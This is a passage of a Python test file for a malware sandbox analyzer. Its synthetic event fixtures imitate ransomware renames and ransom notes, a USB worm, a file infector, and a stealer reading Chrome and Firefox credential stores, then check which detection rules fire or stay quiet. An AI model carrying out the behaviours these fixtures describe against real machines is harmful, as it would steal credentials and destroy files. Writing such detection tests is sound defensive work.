        event(1, "file", "write", pid=1200, name="infector.exe", target=r"C:\Program Files\Notepad++\notepad++.exe"),
    ]
    analysis_id = create_analysis("existing-exe-modified-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings}
    assert "EXISTING_EXECUTABLE_MODIFIED" in rules


def test_installer_writing_its_own_dropped_executable_is_not_flagged_as_modification():
    rows = [
        event(0, "process", "create", pid=1300, ppid=50, name="installer.exe", path=r"C:\Users\analyst\Downloads\installer.exe"),
        event(1, "file", "create", pid=1300, name="installer.exe", target=r"C:\Program Files\MyApp\myapp.exe"),
        event(2, "file", "write", pid=1300, name="installer.exe", target=r"C:\Program Files\MyApp\myapp.exe"),
    ]
    analysis_id = create_analysis("installer-own-drop-write-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings}
    assert "EXISTING_EXECUTABLE_MODIFIED" not in rules


def test_network_share_spread_fixture():
    rows = [
        event(0, "process", "create", pid=1400, ppid=50, name="spreader.exe", path=r"C:\Users\analyst\AppData\Local\Temp\spreader.exe"),
        event(1, "file", "create", pid=1400, name="spreader.exe", target=r"\\FILESERVER\Share\spreader.exe"),
    ]
    analysis_id = create_analysis("network-share-spread-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings}
    assert "NETWORK_SHARE_SPREAD" in rules


def test_normal_install_to_program_files_is_not_flagged_as_removable_drive_write():
    rows = [
        event(0, "process", "create", pid=1500, ppid=50, name="installer.exe", path=r"C:\Users\analyst\Downloads\installer.exe"),
        event(1, "file", "create", pid=1500, name="installer.exe", target=r"C:\Program Files\MyApp\myapp.exe"),
    ]
    analysis_id = create_analysis("normal-install-drive-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings}
    assert "REMOVABLE_DRIVE_WRITE" not in rules
    assert "NETWORK_SHARE_SPREAD" not in rules


def test_ransomware_mass_modification_extension_funneling_and_note():
    pid = 1600
    rows = [event(0, "process", "create", pid=pid, ppid=50, name="crypt.exe", path=r"C:\Users\analyst\AppData\Local\Temp\crypt.exe")]
    directories = [r"C:\Users\analyst\Documents", r"C:\Users\analyst\Pictures", r"C:\Users\analyst\Desktop"]
    for i in range(24):
        directory = directories[i % 3]
        rows.append(event(1 + i * 0.5, "file", "rename", pid=pid, name="crypt.exe", target=f"{directory}\\file{i}.docx.locked"))
    rows.append(event(15, "file", "create", pid=pid, name="crypt.exe", target=r"C:\Users\analyst\Documents\READ_ME.txt"))
    analysis_id = create_analysis("ransomware-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings}
    assert {"MASS_FILE_MODIFICATION", "EXTENSION_FUNNELING", "RANSOM_NOTE_DROPPED"} <= rules
    ransomware_signal = next(item for item in result.category_signals if item.category == "ransomware")
    assert ransomware_signal.confidence > 0


def test_zip_extraction_burst_does_not_elevate_verdict_without_corroboration():
    pid = 1700
    rows = [event(0, "process", "create", pid=pid, ppid=50, name="unzip.exe", path=r"C:\Program Files\7-Zip\7zG.exe")]
    directories = [r"C:\Users\analyst\Documents\extracted", r"C:\Users\analyst\Documents\extracted\src", r"C:\Users\analyst\Documents\extracted\assets"]
    extensions = [".txt", ".png", ".json", ".md", ".csv"]
    for i in range(24):
        directory = directories[i % 3]
        extension = extensions[i % len(extensions)]
        rows.append(event(1 + i * 0.3, "file", "create", pid=pid, name="unzip.exe", target=f"{directory}\\file{i}{extension}"))
        rows.append(event(1.1 + i * 0.3, "file", "write", pid=pid, name="unzip.exe", target=f"{directory}\\file{i}{extension}"))
    analysis_id = create_analysis("zip-extraction-burst-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings}
    assert "EXTENSION_FUNNELING" not in rules
    assert "RANSOM_NOTE_DROPPED" not in rules
    assert result.verdict.level not in {"High risk", "Malicious-like behavior"}


def test_high_entropy_rewrite_detected_from_real_sampled_files(tmp_path):
    pid = 1800
    # MASS_FILE_MODIFICATION only tracks writes inside recognized user-content
    # directories (Documents/Desktop/Pictures/...), so the fixture must nest under one.
    documents = tmp_path / "Documents"
    directories = [documents / "docs", documents / "pics", documents / "desktop"]
    for directory in directories:
        directory.mkdir(parents=True)
    rows = [event(0, "process", "create", pid=pid, ppid=50, name="crypt.exe", path=r"C:\Users\analyst\AppData\Local\Temp\crypt.exe")]
    high_entropy_sample = bytes(range(256)) * 16
    for i in range(24):
        directory = directories[i % 3]
        file_path = directory / f"file{i}.locked"
        file_path.write_bytes(high_entropy_sample)
        rows.append(event(1 + i * 0.5, "file", "write", pid=pid, name="crypt.exe", target=str(file_path)))
    analysis_id = create_analysis("high-entropy-rewrite-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings}
    assert {"MASS_FILE_MODIFICATION", "HIGH_ENTROPY_REWRITE"} <= rules


def test_paths_from_the_sandbox_are_never_opened_on_this_computer(tmp_path, monkeypatch):
    folder = tmp_path / "Documents"
    folder.mkdir()
    rows = [event(0, "process", "create", pid=1800, ppid=50, name="crypt.exe", path=r"C:\Users\analyst\AppData\Local\Temp\crypt.exe")]
    for i in range(24):
        path = folder / f"file{i}.exe"
        path.write_bytes(bytes(range(256)) * 16)
        rows.append(event(1 + i * 0.5, "file", "write", pid=1800, name="crypt.exe", target=str(path)))
    analysis_id = create_analysis("sandbox-paths-fixture", rows)
    with SessionLocal() as db:
        db.add(SandboxRun(id="sandbox-paths", kind="analysis", state="complete", session_id="s", analysis_id=analysis_id, boot_id="b"))
        db.commit()
        real, opened = Path.open, []
        monkeypatch.setattr(Path, "open", lambda self, *args, **options: opened.append(self) or real(self, *args, **options))
        result = analyze(db, analysis_id)
    assert not [path for path in opened if path.is_relative_to(tmp_path)]
    assert "HIGH_ENTROPY_REWRITE" not in {item.rule_id for item in result.findings} and not result.yara_matches


def test_compound_sample_produces_multiple_independent_category_signals():
    rows = [
        event(0, "process", "create", pid=1900, ppid=50, name="worm.exe", path=r"C:\Users\analyst\AppData\Local\Temp\worm.exe"),
        event(1, "file", "create", pid=1900, name="worm.exe", target=r"E:\worm.exe"),
        event(2, "file", "create", pid=1900, name="worm.exe", target=r"E:\autorun.inf"),
        event(0, "process", "create", pid=1901, ppid=50, name="stealer.exe", path=r"C:\Users\analyst\AppData\Local\Temp\stealer.exe"),
        event(1, "file", "open_sensitive", pid=1901, name="stealer.exe", target=r"C:\Users\analyst\AppData\Local\Google\Chrome\User Data\Default\Login Data"),
        event(1.5, "file", "open_sensitive", pid=1901, name="stealer.exe", target=r"C:\Users\analyst\AppData\Local\Google\Chrome\User Data\Default\Cookies"),
        event(2, "file", "open_sensitive", pid=1901, name="stealer.exe", target=r"C:\Users\analyst\AppData\Roaming\Mozilla\Firefox\Profiles\abc.default\key4.db"),
    ]
    analysis_id = create_analysis("compound-multi-category-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    categories = {item.category for item in result.category_signals}
    assert {"worm", "stealer"} <= categories
    assert len(result.category_signals) >= 2


def test_chrome_own_store_access_without_exe_suffix_is_not_flagged():
    """Real native-agent telemetry: process/create events resolve a clean filename
    (chrome.exe) via the full image path, but file/registry/network events carry the
    .NET TraceEvent library's raw ProcessName, which omits the extension (chrome).
    The owning-browser suppression must not silently depend on which form it gets."""
    rows = [
        event(0, "process", "create", pid=4088, ppid=5220, name="chrome.exe", path=r"C:\Program Files\Google\Chrome\Application\chrome.exe"),
        event(1, "file", "open_sensitive", pid=4088, name="chrome", target=r"C:\Users\yrslfclone\AppData\Local\Google\Chrome\User Data\Default\Cookies"),
        event(2, "file", "open_sensitive", pid=4088, name="chrome", target=r"C:\Users\yrslfclone\AppData\Local\Google\Chrome\User Data\Local State"),
    ]
    analysis_id = create_analysis("chrome-no-exe-suffix-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings} | {item.rule_id for item in result.suppressed_findings}
    assert not any(rule_id.startswith("CRED_") for rule_id in rules)


def test_chrome_cache_and_search_index_volume_does_not_fire_mass_modification():
    """A real capture: Chrome's own cache/session churn and Windows Search's own
    index writes are high-volume, multi-directory, and entirely inside each
    application's own AppData footprint -- not the user-content folders ransomware
    actually targets."""
    rows = [event(0, "process", "create", pid=4088, ppid=5220, name="chrome", path=r"C:\Program Files\Google\Chrome\Application\chrome.exe")]
    chrome_dirs = [
        r"C:\Users\yrslfclone\AppData\Local\Google\Chrome\User Data\Default\Cache\Cache_Data",
        r"C:\Users\yrslfclone\AppData\Local\Google\Chrome\User Data\Default\Code Cache\js",
        r"C:\Users\yrslfclone\AppData\Local\Google\Chrome\User Data\Default\Sessions",
    ]
    for i in range(24):
        directory = chrome_dirs[i % 3]
        rows.append(event(1 + i * 0.2, "file", "write", pid=4088, name="chrome", target=f"{directory}\\data_{i}"))
    rows.append(event(0, "process", "create", pid=7292, ppid=988, name="SearchApp", path=r"C:\Windows\SystemApps\Microsoft.Windows.Search_cw5n1h2txyewy\SearchApp.exe"))
    search_dirs = [
        r"C:\Users\yrslfclone\AppData\Local\Packages\Microsoft.Windows.Search_cw5n1h2txyewy\LocalState\ConstraintIndex\a",
        r"C:\Users\yrslfclone\AppData\Local\Packages\Microsoft.Windows.Search_cw5n1h2txyewy\LocalState\ConstraintIndex\b",
        r"C:\Users\yrslfclone\AppData\Local\Packages\Microsoft.Windows.Search_cw5n1h2txyewy\LocalState\Indexed",
    ]
    for i in range(24):
        directory = search_dirs[i % 3]
        rows.append(event(1 + i * 0.2, "file", "write", pid=7292, name="SearchApp", target=f"{directory}\\entry_{i}.txt"))
    analysis_id = create_analysis("appdata-volume-noise-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings}
    assert "MASS_FILE_MODIFICATION" not in rules


def test_installed_readme_is_not_flagged_as_ransom_note():
    rows = [
        event(0, "process", "create", pid=3444, ppid=50, name="winrar-x64-723tr", path=r"C:\Users\analyst\Downloads\winrar-x64-723tr.exe"),
        event(1, "file", "create", pid=3444, name="winrar-x64-723tr", target=r"C:\Program Files\WinRAR\ReadMe.txt"),
    ]
    analysis_id = create_analysis("installed-readme-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings}
    assert "RANSOM_NOTE_DROPPED" not in rules


def test_ransom_note_in_desktop_is_still_flagged():
    rows = [
        event(0, "process", "create", pid=2200, ppid=50, name="crypt.exe", path=r"C:\Users\analyst\AppData\Local\Temp\crypt.exe"),
        event(1, "file", "create", pid=2200, name="crypt.exe", target=r"C:\Users\analyst\Desktop\HOW_TO_RECOVER_FILES.txt"),
    ]
    analysis_id = create_analysis("ransom-note-desktop-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings}
    assert "RANSOM_NOTE_DROPPED" in rules


def test_webview2_own_profile_access_and_bundled_readme_are_not_flagged():
    """msedgewebview2 is Edge's engine embedded into other apps (e.g. WinRAR's UI);
    it owns its EBWebView profile, and Chromium profile directories ship a bare,
    extension-less README of their own -- neither is credential theft or a note."""
    rows = [
        event(0, "process", "create", pid=4516, ppid=50, name="msedgewebview2", path=r"C:\Program Files (x86)\Microsoft\EdgeWebView\Application\msedgewebview2.exe"),
        event(1, "file", "open_sensitive", pid=4516, name="msedgewebview2", target=r"C:\Users\analyst\AppData\Local\Temp\WinRAR.exe.WebView2\EBWebView\Local State"),
        event(2, "file", "create", pid=4516, name="msedgewebview2", target=r"C:\Users\analyst\AppData\Local\Temp\WinRAR.exe.WebView2\EBWebView\Default\README"),
    ]
    analysis_id = create_analysis("webview2-own-profile-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings} | {item.rule_id for item in result.suppressed_findings}
    assert not any(rule_id.startswith("CRED_") for rule_id in rules)
    assert "RANSOM_NOTE_DROPPED" not in rules


def test_system_pid4_credential_store_access_is_not_flagged():
    """Windows' Cache Manager can attribute memory-mapped/lazy-writer I/O on a file
    to the kernel System process rather than the app that owns the mapping."""
    rows = [
        event(0, "file", "open_sensitive", pid=4, name="System", target=r"C:\Users\analyst\AppData\Local\Google\Chrome\User Data\Local State"),
    ]
    analysis_id = create_analysis("system-pid4-cred-fixture", rows)
    with SessionLocal() as db:
        result = analyze(db, analysis_id)
    rules = {item.rule_id for item in result.findings} | {item.rule_id for item in result.suppressed_findings}
    assert not any(rule_id.startswith("CRED_") for rule_id in rules)


def test_a_reused_pid_does_not_replace_the_opened_file():
    runner = event(0, "process", "create", pid=100, name="LocalRun.Runner.exe", path=r"C:\Program Files\LocalRun\LocalRun.Runner.exe", target="LocalRun.Runner.exe")
    earlier = event(1, "process", "create", pid=896, ppid=600, name="dllhost.exe", path=r"C:\Windows\System32\dllhost.exe", target="dllhost.exe")
    sample = event(2, "process", "create", pid=897, ppid=100, name="sample.exe", path=r"C:\Users\lab\Downloads\sample.exe", target="sample.exe")
    later = event(9, "process", "create", pid=898, ppid=600, name="updater.exe", path=r"C:\Program Files\Updater\updater.exe", target="updater.exe")
    analysis_id = create_analysis("reused-pid", [runner, earlier, sample, later])
    with SessionLocal() as db:
        db.get(Analysis, analysis_id).root_process_pid = 896  # all that the runner knows
        db.commit()
        assert analyze(db, analysis_id).root_process["name"] == "sample.exe"
